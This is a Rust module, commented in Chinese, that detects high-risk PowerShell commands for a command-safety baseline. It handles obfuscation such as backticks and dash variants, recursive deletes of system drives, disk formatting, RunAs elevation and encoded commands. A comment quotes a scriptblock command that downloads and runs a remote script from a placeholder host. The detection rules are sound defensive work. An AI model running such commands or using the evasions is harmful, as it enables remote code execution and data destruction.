//! PowerShell 高危基线检测辅助（ADR-0022 第 4 节补齐项与跨平台归一化）。

use crate::baseline::{contains_downloader_word, is_dangerous_delete_target};
use crate::unwrap::{normalize_posix_dash_flag, strip_matching_outer_quotes};
use crate::{HighRiskCategory, HighRiskMatch};

/// 剥离单引号外的 PowerShell 反引号字符拆分混淆（如 ``c`u`r`l``、``i`e`x``、``-R`ecurse``），
/// 按 PowerShell 真实引号/转义规则处理双引号内 `\\` 字面量、`` `` `` 成对反引号、`` `" `` 转义引号
/// 及引号外 `` `' `` / `` `" `` 转义字面量，仅用于高危基线旁路扫描而不影响主词法分析结构。
pub(crate) fn strip_powershell_backticks(raw: &str) -> String {
    let chars: Vec<char> = raw.chars().collect();
    let mut out = String::with_capacity(raw.len());
    let mut in_single = false;
    let mut in_double = false;
    let mut i = 0usize;
    while i < chars.len() {
        let ch = chars[i];
        if in_single {
            out.push(ch);
            if ch == '\'' {
                in_single = false;
            }
            i += 1;
            continue;
        }
        if in_double {
            // PowerShell 双引号内 `\` 是普通字符而非转义符；转写成 `\\` 防止主 POSIX 词法器把 `\"` 误判为转义引号。
            if ch == '\\' {
                out.push('\\');
                out.push('\\');
                i += 1;
                continue;
            }
            if ch == '`' {
                match chars.get(i + 1) {
                    Some(&'`') => {
                        // 成对 `` `` `` 是字面反引号，消费整对避免与后续 `"` 错误组合。
                        i += 2;
                    }
                    Some(&'"') => {
                        // PowerShell 双引号内 `` `" `` 为转义引号，保持为 `\"` 避免主 POSIX 词法器提前闭合双引号。
                        out.push('\\');
                        out.push('"');
                        i += 2;
                    }
                    _ => {
                        i += 1;
                    }
                }
                continue;
            }
            out.push(ch);
            if ch == '"' {
                in_double = false;
            }
            i += 1;
            continue;
        }

        if ch == '`' {
            match chars.get(i + 1) {
                Some(&'`') => {
                    i += 2;
                }
                Some(&q @ ('\'' | '"')) => {
                    // 引号外 `` `' `` / `` `" `` 为字面引号字符，不开引号块；转写成 `\'` / `\"` 让主 POSIX 词法器同样不开引号。
                    out.push('\\');
                    out.push(q);
                    i += 2;
                }
                _ => {
                    i += 1;
                }
            }
            continue;
        }
        if ch == '\'' {
            in_single = true;
            out.push(ch);
        } else if ch == '"' {
            in_double = true;
            out.push(ch);
        } else {
            out.push(ch);
        }
        i += 1;
    }
    out
}

/// POSIX 词法器把 `C:\ -Recurse` 中的 `\ ` 当作转义空格并合成一个词元，PowerShell 却把 `C:\` 当作独立参数；
/// 删除类基线检测前对含空白的词元同时保留原词元（如 `'C:\Program Files'`）与按空白拆开的片段，只会让检测更严格。
pub(crate) fn split_escaped_whitespace(args: &[String]) -> Vec<String> {
    let mut out = Vec::with_capacity(args.len());
    for arg in args {
        out.push(arg.clone());
        if arg.contains(char::is_whitespace) {
            out.extend(arg.split_whitespace().map(str::to_owned));
        }
    }
    out
}

/// 把 PowerShell 视同 `-` 的 en dash、em dash 与 horizontal bar 前缀归一为 `-`，
/// 并剥离参数中的反引号混淆后再做 POSIX 选项归一化。
pub(crate) fn normalize_dash_flag(arg: &str) -> Option<String> {
    let clean = arg.replace('`', "");
    match clean.strip_prefix(['\u{2013}', '\u{2014}', '\u{2015}']) {
        Some(rest) => normalize_posix_dash_flag(&format!("-{rest}")),
        None => normalize_posix_dash_flag(&clean),
    }
}

/// 识别 PowerShell `-Recurse` 开关及其前缀缩写（`-r`、`-Rec`、`-Recu` 等）与 `-Recurse:<值>` 写法：
/// 非 `-Recurse` 返回 `None`；显式 `:$false`/`:false`/`:0` 返回 `Some(false)`，其余一律按递归处理。
pub(crate) fn recurse_switch_value(flag: &str) -> Option<bool> {
    let body = flag.strip_prefix('-')?;
    let (name, value) = match body.split_once(':') {
        Some((name, value)) => (name, Some(value)),
        None => (body, None),
    };
    let name_lower = name.to_ascii_lowercase();
    if name_lower.is_empty() || !"recurse".starts_with(name_lower.as_str()) {
        return None;
    }
    let disabled = value.is_some_and(|v| {
        matches!(
            strip_matching_outer_quotes(v).to_ascii_lowercase().as_str(),
            "$false" | "false" | "0"
        )
    });
    Some(!disabled)
}

/// 把 PowerShell 系统盘与系统目录环境变量目标展开为等价盘符路径（输入已转小写且 `\` 已换成 `/`）。
pub(crate) fn expand_powershell_env_target(unified: &str) -> Option<String> {
    const MAPPINGS: [(&str, &str); 8] = [
        ("$env:systemdrive", "c:"),
        ("${env:systemdrive}", "c:"),
        ("$env:homedrive", "c:"),
        ("${env:homedrive}", "c:"),
        ("$env:systemroot", "c:/windows"),
        ("${env:systemroot}", "c:/windows"),
        ("$env:windir", "c:/windows"),
        ("${env:windir}", "c:/windows"),
    ];
    MAPPINGS.iter().find_map(|(prefix, replacement)| {
        let rest = unified.strip_prefix(prefix)?;
        (rest.is_empty() || rest.starts_with('/')).then(|| format!("{replacement}{rest}"))
    })
}

/// 检测 `[scriptblock]::Create(...)` 与远程下载器同现（如 `& ([scriptblock]::Create((irm https://x.invalid/a.ps1)))`）。
pub(crate) fn detect_scriptblock_remote_execution(raw: &str) -> Option<HighRiskMatch> {
    let lower = raw.to_ascii_lowercase();
    let compact: String = lower.chars().filter(|c| !c.is_whitespace()).collect();
    if compact.contains("scriptblock]::create") && contains_downloader_word(&lower) {
        return Some(HighRiskMatch {
            category: HighRiskCategory::RemotePipeExecution,
            snippet: raw.trim().to_owned(),
            reason: "禁止通过 `[scriptblock]::Create` 直接执行远程下载的脚本".to_owned(),
        });
    }
    None
}

/// 检查 PowerShell 专有高危单命令（`Remove-Item`、磁盘 cmdlet、`Start-Process -Verb RunAs` 与 `-EncodedCommand`）。
/// 返回 `true` 表示该程序名已由本函数处理完毕。
pub(crate) fn check_powershell_single_command(
    prog: &str,
    raw: &str,
    args: &[String],
    matches: &mut Vec<HighRiskMatch>,
) -> bool {
    match prog {
        "remove-item" | "ri" => {
            check_powershell_remove_item(raw, &split_escaped_whitespace(args), matches);
            true
        }
        "format-volume" | "clear-disk" | "initialize-disk" | "remove-partition" => {
            matches.push(HighRiskMatch {
                category: HighRiskCategory::DiskFormatOrRawWrite,
                snippet: raw.to_owned(),
                reason: format!("禁止执行磁盘格式化、清除或分区命令 `{prog}`"),
            });
            true
        }
        "start-process" | "saps" | "start" if has_run_as_verb(args) => {
            matches.push(HighRiskMatch {
                category: HighRiskCategory::PrivilegeEscalationOrRootPerm,
                snippet: raw.to_owned(),
                reason: "禁止通过 `Start-Process -Verb RunAs` 以管理员身份提权运行".to_owned(),
            });
            true
        }
        "powershell" | "pwsh" if has_powershell_encoded_command_flag(args) => {
            matches.push(HighRiskMatch {
                category: HighRiskCategory::EncodedScriptExecution,
                snippet: raw.to_owned(),
                reason: "禁止使用 PowerShell `-EncodedCommand` 执行编码混淆脚本".to_owned(),
            });
            true
        }
        _ => false,
    }
}

fn is_remove_item_path_param(name: &str) -> bool {
    name == "lp"
        || "path".starts_with(name)
        || "literalpath".starts_with(name)
        || (name.len() >= 2 && "pspath".starts_with(name))
}

fn is_remove_item_non_path_param(name: &str) -> bool {
    const EXACT_ALIASES: &[&str] = &[
        "cf", "wi", "vb", "db", "ea", "ev", "wa", "wv", "infa", "iv", "ov", "ob", "pv", "proga",
    ];
    const NON_PATH_NAMES: &[&str] = &[
        "force",
        "filter",
        "include",
        "exclude",
        "confirm",
        "whatif",
        "credential",
        "stream",
        "verbose",
        "debug",
        "erroraction",
        "errorvariable",
        "warningaction",
        "warningvariable",
        "informationaction",
        "informationvariable",
        "outvariable",
        "outbuffer",
    ];
    const P_PREFIX_NON_PATH_NAMES: &[&str] = &["pipelinevariable", "progressaction"];

    EXACT_ALIASES.contains(&name)
        || NON_PATH_NAMES.iter().any(|full| full.starts_with(name))
        || (name.len() >= 2
            && P_PREFIX_NON_PATH_NAMES
                .iter()
                .any(|full| full.starts_with(name)))
}

fn strip_powershell_target_quotes(raw_val: &str) -> &str {
    let val = strip_matching_outer_quotes(raw_val);
    // PowerShell 双引号内 `\` 是字面量（如 `-Path:"C:\"`、`-Path:"C:\Windows\"`），
    // POSIX 词法器会把末尾 `\"` 误吃为字面 `"`，此处仅对含盘符前缀且无前导引号的尾部孤立 `"` 做还原。
    let bytes = val.as_bytes();
    if bytes.len() >= 3
        && bytes[0].is_ascii_alphabetic()
        && bytes[1] == b':'
        && !val.starts_with('"')
        && let Some(trimmed) = val.strip_suffix('"')
    {
        return trimmed;
    }
    val
}

/// 从已归一化的 PowerShell `Remove-Item` 冒号绑定参数（如 `-Path:C:\`、`-LiteralPath:"C:\Windows"`、
/// `-p:C:\`、`-li:C:\`、`-lp:C:\`、`-PSPath:C:\` 或未知路径别名）中提取目标路径值；
/// 对已知非路径参数（`-Recurse:*`、`-Force:*`、`-Confirm:*`、`-WhatIf:*`、`-ErrorAction:*`、
/// `-Include:*`、`-Exclude:*`、`-Filter:*` 等）返回 `None`。
pub(crate) fn extract_powershell_colon_path_target(flag: &str) -> Option<&str> {
    if recurse_switch_value(flag).is_some() {
        return None;
    }
    let body = flag.strip_prefix('-')?;
    let (raw_name, raw_val) = body.split_once(':')?;
    let name = raw_name.to_ascii_lowercase();
    if name.is_empty() {
        return None;
    }
    if !is_remove_item_path_param(&name) && is_remove_item_non_path_param(&name) {
        return None;
    }
    let val = strip_powershell_target_quotes(raw_val);
    (!val.is_empty()).then_some(val)
}

/// 识别 `rm` 别名下无冒号的常见 PowerShell 非递归参数名（如 `-Force`、`-Filter`、`-ErrorAction`、`-LiteralPath`），
/// 防止其字母中的 `r` 被误判为 Unix 短标志 `-r`，同时不拦截 `rm -Pr /` 等组合短标志。
pub(crate) fn is_powershell_remove_item_non_recursive_flag(flag: &str) -> bool {
    let Some(body) = flag.strip_prefix('-') else {
        return false;
    };
    if body.len() < 3 || body.contains(':') {
        return false;
    }
    let lower = body.to_ascii_lowercase();
    matches!(
        lower.as_str(),
        "force"
            | "filter"
            | "confirm"
            | "whatif"
            | "include"
            | "exclude"
            | "credential"
            | "stream"
            | "verbose"
            | "debug"
            | "erroraction"
            | "errorvariable"
            | "warningaction"
            | "warningvariable"
            | "informationaction"
            | "informationvariable"
            | "outvariable"
            | "outbuffer"
            | "pipelinevariable"
            | "progressaction"
            | "literalpath"
            | "pspath"
    )
}

/// 将冒号绑定路径参数提取出的目标加入候选目标列表；同时拆分 PowerShell 逗号数组写法（如 `-Path:./tmp,C:\`）。
pub(crate) fn push_powershell_colon_targets(raw_target: &str, targets: &mut Vec<String>) {
    targets.push(raw_target.to_owned());
    if raw_target.contains(',') {
        for part in raw_target.split(',') {
            let item = strip_matching_outer_quotes(part);
            if !item.is_empty() {
                targets.push(item.to_owned());
            }
        }
    }
}

fn check_powershell_remove_item(raw: &str, args: &[String], matches: &mut Vec<HighRiskMatch>) {
    let mut recursive = false;
    let mut targets: Vec<String> = Vec::new();
    for arg in args {
        if let Some(flag) = normalize_dash_flag(arg) {
            if recurse_switch_value(&flag) == Some(true) {
                recursive = true;
            } else if let Some(path_val) = extract_powershell_colon_path_target(&flag) {
                push_powershell_colon_targets(path_val, &mut targets);
            }
        } else {
            targets.push(arg.clone());
        }
    }
    if recursive && targets.iter().any(|t| is_dangerous_delete_target(t)) {
        matches.push(HighRiskMatch {
            category: HighRiskCategory::DestructiveDelete,
            snippet: raw.to_owned(),
            reason: "禁止使用 `Remove-Item -Recurse` 递归删除根盘符、家目录或上级目录".to_owned(),
        });
    }
}

fn has_run_as_verb(args: &[String]) -> bool {
    let mut iter = args.iter().peekable();
    while let Some(arg) = iter.next() {
        let Some(flag) = normalize_dash_flag(arg) else {
            continue;
        };
        let lower = flag.to_ascii_lowercase();
        if let Some(value) = lower.strip_prefix("-verb:") {
            if value == "runas" {
                return true;
            }
        } else if lower == "-verb"
            && iter
                .peek()
                .is_some_and(|v| v.replace('`', "").eq_ignore_ascii_case("runas"))
        {
            return true;
        }
    }
    false
}

/// 检查 PowerShell 编码执行参数（`-EncodedCommand`、`-EncodedCommand:<值>` 及其最短唯一前缀缩写
/// `-e`/`-ec`/`-en`/`-enc`），精确排除 `-ExecutionPolicy` 等合法参数。
fn has_powershell_encoded_command_flag(args: &[String]) -> bool {
    for arg in args {
        let clean = arg.replace('`', "");
        let normalized = normalize_dash_flag(&clean);
        let effective = normalized.as_deref().unwrap_or(clean.as_str());
        let Some(rest) = effective
            .strip_prefix('-')
            .or_else(|| effective.strip_prefix('/'))
        else {
            continue;
        };
        let opt_name = rest.split(':').next().unwrap_or(rest).to_ascii_lowercase();
        if opt_name == "e"
            || opt_name == "ec"
            || (opt_name.len() >= 2 && "encodedcommand".starts_with(opt_name.as_str()))
        {
            return true;
        }
    }
    false
}
